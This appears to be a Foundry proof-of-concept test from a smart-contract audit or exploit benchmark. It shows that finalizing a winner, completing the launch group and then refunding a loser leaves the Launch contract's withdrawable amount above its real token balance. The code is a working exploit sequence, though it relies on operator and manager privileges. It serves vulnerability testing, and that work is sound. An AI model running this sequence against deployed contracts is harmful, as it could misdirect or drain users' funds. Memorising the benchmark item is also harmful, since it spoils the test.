// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_455_L04b1_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(operator);
        _protocol(address(launch));
        _victim(user2);

        _setupLaunchGroup();

        bytes32[] memory ids = new bytes32[](2);
        ids[0] = testLaunchParticipationId;
        ids[1] = keccak256("loser");

        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;

        ParticipationRequest[] memory reqs = _setupParticipations(ids, users);

        _finalizeWinner(ids[0]);
        _setCompleted();
        _refundLoser(ids[1], reqs[1].userId);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        uint256 balance = currency.balanceOf(address(launch));
        assertGt(withdrawable, balance, "withdrawable does not exceed balance");
    }

    function _finalizeWinner(bytes32 winnerId) private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = winnerId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
    }

    function _setCompleted() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _refundLoser(bytes32 participationId, bytes32 userId) private {
        ClaimRefundRequest memory claim = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user2,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(claim));
        vm.prank(user2);
        launch.claimRefund(claim, sig);
    }
}
